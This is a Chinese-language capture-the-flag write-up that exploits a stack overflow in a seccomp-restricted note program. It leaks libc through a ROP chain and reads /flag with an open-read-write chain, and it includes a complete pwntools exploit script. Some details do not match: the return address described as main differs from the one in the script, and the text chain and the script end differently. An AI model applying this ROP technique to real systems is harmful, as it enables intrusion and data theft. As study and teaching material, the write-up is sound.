# draft 题解

输入超过 0x40 字节后，draft 会打印缓冲区内容再返回。这个输出看着像诊断信息，后面泄漏 `puts` 时正好能用上。

附件的保护如下：

```
$ checksec --file=draft
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fe000)
    RUNPATH:    b'.'
    Stripped:   No
```

地址没有 PIE 随机化，`vuln`、GOT 和 gadget 都能按固定地址使用；栈上也没有 canary。后面还要注意 `setup_seccomp` 对系统调用的限制。

![checksec](images/01-checksec.png)

*图 1*

正常输入会提示校验通过。超过 0x40 字节时，它改走诊断分支，把缓冲区前 0x40 字节写出来，再输出换行：

```
笔记 v0.9  ·  离线 · 单文件
每次保存都会自动做一次内容校验。

要记点什么？写完回车保存：
note> 买牛奶

[保存] 已写入 ./notes/draft.note
[诊断] 校验通过，草稿已归档。
```

```
note> AAAAAAAA...（超过 0x40）

[保存] 已写入 ./notes/draft.note
[诊断] 超出缓冲区，校验失败，转储现场：
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

Ghidra 里这个函数长这样：

![vuln](images/02-vuln-ghidra.png)

*图 2：Ghidra 里 vuln，`read` 能读 0x200，缓冲区只有 0x40*

`local_58` 是缓冲区，`local_10` 是 `read` 的返回值。超过 0x40 走 else，`write(1, buf, 0x40)` 之后再补一个换行。

源码里 `buf` 是 0x40 字节。实际栈帧里它从 `rbp-0x50` 开始，`read` 的返回值放在 `rbp-0x8`：

```
pwndbg> disassemble vuln
   0x00000000004012dd <+0>:	push   rbp
   0x00000000004012de <+1>:	mov    rbp,rsp
   0x00000000004012e1 <+4>:	sub    rsp,0x50
   ...
   0x0000000000401308 <+43>:	lea    rax,[rbp-0x50]
   0x0000000000401319 <+60>:	call   0x401060 <read@plt>
   0x000000000040131e <+65>:	mov    QWORD PTR [rbp-0x8],rax
   ...
   0x000000000040136f <+146>:	leave
   0x0000000000401370 <+147>:	ret
End of assembler dump.
```

因此偏移按栈上的地址算：`buf` 到 saved rbp 是 0x50，再加 8 字节 saved rbp，到返回地址一共 88 字节。这里不能直接拿源码里的数组长度 0x40 来算。

`execve` 被 seccomp 直接拦截，不能用常见的 `system("/bin/sh")`。程序也没有 `system` 符号：

```
pwndbg> p system
No symbol "system" in current context.
```

过滤规则里明确把 `execve` 设成 `KILL_PROCESS`：

```c
BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, __NR_execve, 0, 1),
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
```

所以这里直接用 `open`、`read`、`write` 把 `/flag` 读出来。

`open`、`read`、`write` 的地址在 libc 里，先从 GOT 读出 `puts` 的运行时地址，再算 libc 基址。这里用 ROP 调 `write(1, puts@got, 8)`；不用 `puts` 输出地址，是因为它会在空字节处停，`write` 则固定写 8 字节。

```
padding(88) + pop_rdi + 1
            + pop_rsi + puts@got
            + pop_rdx + 8
            + write@plt
            + main
```

```
$ ROPgadget --binary draft | grep -E 'pop (rdi|rsi|rdx)'
0x0000000000401176 : pop rdi ; ret
0x0000000000401180 : pop rdx ; ret
0x000000000040117b : pop rsi ; ret
```

PLT 和 GOT 的地址在 gdb 里直接看：

```
pwndbg> p puts
$1 = {<text variable, no debug info>} 0x401030 <puts@plt>
pwndbg> p write
$2 = {<text variable, no debug info>} 0x401040 <write@plt>
pwndbg> got
[0x404000] puts@GLIBC_2.2.5  -> 0x401036 (puts@plt+6)
[0x404008] write@GLIBC_2.2.5 -> 0x401046 (write@plt+6)
[0x404018] read@GLIBC_2.2.5  -> 0x401066 (read@plt+6)
```

![gadget](images/03-gadget.png)

*图 3：draft 的 GOT，puts 在 0x404000*

诊断文本后面固定跟着 0x40 字节和一个换行。先把它们读掉，接下来的 8 字节才是 `puts` 地址：

```python
io.recvuntil("[诊断] 超出缓冲区，校验失败，转储现场：".encode())
io.recvn(0x40)
io.recvline()
leak = u64(io.recvn(8))
libc.address = leak - libc.symbols['puts']
```

![leak](images/04-leak.png)

*图 4*

有了 libc 基址，第二次输入就能搭读文件的链：先用 `read` 把 `/flag\0` 写到 `.bss` 的 `0x404800`，再 `open` 它。容器里 `open` 返回 fd 3，后两次调用分别把文件内容读进这块缓冲区、写到 stdout。

```
padding(88)
+ pop_rdi + 0
+ pop_rsi + scratch
+ pop_rdx + 6
+ read              # read(0, scratch, 6)，写入 "/flag\0"
+ pop_rdi + scratch
+ pop_rsi + 0
+ pop_rdx + 0
+ open              # open("/flag", 0)
+ pop_rdi + 3
+ pop_rsi + scratch
+ pop_rdx + 0x100
+ read              # read(3, scratch, 0x100)
+ pop_rdi + 1
+ pop_rsi + scratch
+ pop_rdx + 0x100
+ write             # write(1, scratch, 0x100)
+ pop_rdi + 0
+ exit
```

路径要发 6 个字节 `/flag\x00`，不能用 `sendline`，否则换行也会进文件名。第二次溢出同样会先打印 0x40 字节；脚本把这段输出读完后，才发送路径。

完整 exp：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
elf = ELF('./draft', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./draft')

POP_RDI, POP_RSI, POP_RDX = 0x401176, 0x40117b, 0x401180
OFFSET = 0x50 + 8
SCRATCH = 0x404800
DIAG = "[诊断] 超出缓冲区，校验失败，转储现场：".encode()


def dump():
    p.recvn(0x40)
    p.recvline()


# 第一轮：write(1, puts@got, 8) 泄 libc，然后回 main
p.recvuntil(b'note> ')
p.sendline(
    b'A' * OFFSET
    + p64(POP_RDI) + p64(1)
    + p64(POP_RSI) + p64(elf.got['puts'])
    + p64(POP_RDX) + p64(8)
    + p64(elf.plt['write'])
    + p64(0x401371)
)
p.recvuntil(DIAG)
dump()
libc.address = u64(p.recvn(8)) - libc.sym['puts']

# 第二轮：open("/flag") -> read -> write
p.recvuntil(b'note> ')
rop = b'A' * OFFSET
rop += p64(POP_RDI) + p64(0) + p64(POP_RSI) + p64(SCRATCH) + p64(POP_RDX) + p64(6) + p64(libc.sym['read'])
rop += p64(POP_RDI) + p64(SCRATCH) + p64(POP_RSI) + p64(0) + p64(POP_RDX) + p64(0) + p64(libc.sym['open'])
rop += p64(POP_RDI) + p64(3) + p64(POP_RSI) + p64(SCRATCH) + p64(POP_RDX) + p64(0x100) + p64(libc.sym['read'])
rop += p64(POP_RDI) + p64(1) + p64(POP_RSI) + p64(SCRATCH) + p64(POP_RDX) + p64(0x100) + p64(libc.sym['write'])

p.sendline(rop)
p.recvuntil(DIAG)
dump()
p.send(b'/flag\x00')          # 不能 sendline，带换行 open 会失败

out = p.recvall(timeout=3)
print(out.split(b'\x00')[0].decode(errors='replace'), end='')

```

本地运行能看到泄漏的地址和最终 flag：

```
$ cd source && python3 ../writeup/solve.py
[+] puts leak = 0x7465400a3e10
[+] libc base = 0x746540023000

flag{local_test_flag}
```

![getshell](images/05-getshell.png)

*图 5*

第一轮链尾跳回 `main`，否则泄完 `puts` 后程序就退出了，第二轮 ORW 没有输入机会。
